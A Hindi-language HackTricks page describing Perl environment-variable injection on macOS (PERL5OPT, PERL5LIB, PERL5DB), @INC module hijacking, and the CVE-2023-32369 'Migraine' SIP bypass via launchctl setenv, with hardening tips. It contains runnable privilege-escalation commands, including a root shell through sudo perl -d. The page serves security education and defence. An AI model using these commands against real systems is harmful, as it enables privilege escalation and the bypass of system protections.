# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>macOS Perl अनुप्रयोगों में इंजेक्शन

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>`PERL5OPT` और `PERL5LIB` परिवेश चर के माध्यम से

परिवेश चर **`PERL5OPT`** का उपयोग करके **Perl** से इंटरप्रेटर शुरू होते ही मनमाने कमांड चलवाना संभव है (लक्ष्य स्क्रिप्ट की पहली पंक्ति को पार्स किए जाने से भी **पहले** )।  
उदाहरण के लिए, यह स्क्रिप्ट बनाएँ:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

अब **परिवेश चर एक्सपोर्ट करें** और **perl** स्क्रिप्ट चलाएँ:

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

एक अन्य विकल्प Perl मॉड्यूल बनाना है (जैसे, `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

फिर परिवेश चरों का उपयोग करें, ताकि मॉड्यूल अपने-आप खोजा और लोड किया जाए:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>अन्य दिलचस्प परिवेश चर

- **`PERL5DB`** – जब इंटरप्रेटर को **`-d`** (डिबगर) फ़्लैग के साथ शुरू किया जाता है, तो `PERL5DB` की सामग्री डिबगर संदर्भ के *भीतर* Perl कोड के रूप में निष्पादित होती है।  
  यदि आप किसी विशेषाधिकार-प्राप्त Perl प्रक्रिया के परिवेश **और** कमांड-लाइन फ़्लैग, दोनों को प्रभावित कर सकते हैं, तो आप कुछ ऐसा कर सकते हैं:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – Windows पर यह चर नियंत्रित करता है कि शेल शुरू करने की आवश्यकता होने पर Perl कौन-सा शेल एक्ज़ीक्यूटेबल इस्तेमाल करेगा। इसका उल्लेख यहाँ केवल पूर्णता के लिए किया गया है, क्योंकि यह macOS पर प्रासंगिक नहीं है।

हालाँकि `PERL5DB` के लिए `-d` स्विच ज़रूरी है, लेकिन ऐसे रखरखाव या इंस्टॉलर स्क्रिप्ट मिलना आम है जिन्हें विस्तृत समस्या-निवारण के लिए यह फ़्लैग चालू रखकर *root* के रूप में चलाया जाता है। इससे यह चर विशेषाधिकार बढ़ाने का एक वैध रास्ता बन जाता है।

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>डिपेंडेंसी के माध्यम से (@INC का दुरुपयोग)

यह सूची देखना संभव है कि Perl किन इनक्लूड पथों को खोजेगा (**`@INC`**):

```bash
perl -e 'print join("\n", @INC)'
```

macOS 13/14 पर सामान्य आउटपुट ऐसा दिखता है:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

लौटाए गए कुछ फ़ोल्डर तो मौजूद भी नहीं हैं, हालाँकि **`/Library/Perl/5.30`** मौजूद है, SIP द्वारा *सुरक्षित नहीं* है और SIP-सुरक्षित फ़ोल्डरों *से पहले* है। इसलिए, यदि आप *root* के रूप में लिख सकते हैं, तो आप एक दुर्भावनापूर्ण मॉड्यूल (जैसे, `File/Basename.pm`) रख सकते हैं, जिसे उस मॉड्यूल को इम्पोर्ट करने वाली कोई भी विशेषाधिकार-प्राप्त स्क्रिप्ट *वरीयता के आधार पर* लोड करेगी।

> [!WARNING]
> आपको अभी भी `/Library/Perl` में लिखने के लिए **root** की ज़रूरत होगी, और macOS लिखने की कार्रवाई करने वाली प्रक्रिया के लिए *Full Disk Access* माँगते हुए **TCC** प्रॉम्प्ट दिखाएगा।

उदाहरण के लिए, यदि कोई स्क्रिप्ट **`use File::Basename;`** इम्पोर्ट कर रही है, तो हमलावर-नियंत्रित कोड वाली `/Library/Perl/5.30/File/Basename.pm` बनाना संभव होगा।

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Migration Assistant के ज़रिए SIP को बायपास करना (CVE-2023-32369 “Migraine”)

मई 2023 में Microsoft ने **CVE-2023-32369** का खुलासा किया, जिसका उपनाम **Migraine** है। यह पोस्ट-एक्सप्लॉइटेशन तकनीक *root* हमलावर को **System Integrity Protection (SIP) को पूरी तरह बायपास** करने देती है।  
कमज़ोर घटक **`systemmigrationd`** है—एक ऐसा डेमन जिसे **`com.apple.rootless.install.heritable`** एंटाइटलमेंट प्राप्त है। इस डेमन द्वारा शुरू की गई कोई भी चाइल्ड प्रक्रिया यह एंटाइटलमेंट विरासत में पाती है और इसलिए SIP प्रतिबंधों के **बाहर** चलती है।<sup>[[1]](#references)</sup>

शोधकर्ताओं द्वारा पहचाने गए चाइल्ड प्रोसेस में Apple द्वारा हस्ताक्षरित यह इंटरप्रेटर भी शामिल है:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

चूँकि Perl `PERL5OPT` का और Bash `BASH_ENV` का सम्मान करता है, इसलिए डेमन के *परिवेश* में छेड़छाड़ करना, SIP-रहित संदर्भ में मनमाने कोड का निष्पादन पाने के लिए पर्याप्त है:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

जब `migrateLocalKDC` चलता है, तो `/usr/bin/perl` दुर्भावनापूर्ण `PERL5OPT` के साथ शुरू होता है और `/private/tmp/migraine.sh` को *SIP फिर से सक्षम होने से पहले* चलाता है। उस स्क्रिप्ट से आप, उदाहरण के लिए, पेलोड को **`/System/Library/LaunchDaemons`** के अंदर कॉपी कर सकते हैं या किसी फ़ाइल को **मिटाना असंभव** बनाने के लिए उसे `com.apple.rootless` विस्तारित एट्रिब्यूट दे सकते हैं।

Apple ने macOS **Ventura 13.4**, **Monterey 12.6.6** और **Big Sur 11.7.7** में इस समस्या को ठीक कर दिया है, लेकिन पुराने या पैच न किए गए सिस्टम अब भी असुरक्षित हैं।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>सुरक्षा मज़बूत करने की सिफ़ारिशें

1. **खतरनाक वेरिएबल साफ़ करें** – विशेषाधिकार-प्राप्त launchdaemon या cron जॉब को साफ़-सुथरे परिवेश से शुरू होना चाहिए (`launchctl unsetenv PERL5OPT`, `env -i` आदि)।
2. **इंटरप्रेटर को root के रूप में चलाने से बचें** , जब तक कि यह बिल्कुल आवश्यक न हो। कंपाइल किए गए बाइनरी इस्तेमाल करें या शुरुआती चरण में ही विशेषाधिकार छोड़ दें।
3. **स्क्रिप्ट को `-T` (taint mode) के साथ दें** , ताकि taint जाँच सक्षम होने पर Perl `PERL5OPT` और अन्य असुरक्षित स्विचों को अनदेखा करे।
4. **macOS को अद्यतन रखें** – मौजूदा रिलीज़ में “Migraine” के लिए पूरी तरह पैच उपलब्ध है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Microsoft Security Blog – macOS की नई कमजोरी, Migraine, System Integrity Protection को बायपास कर सकती है (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS: भाग 1 - SIP बायपास](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
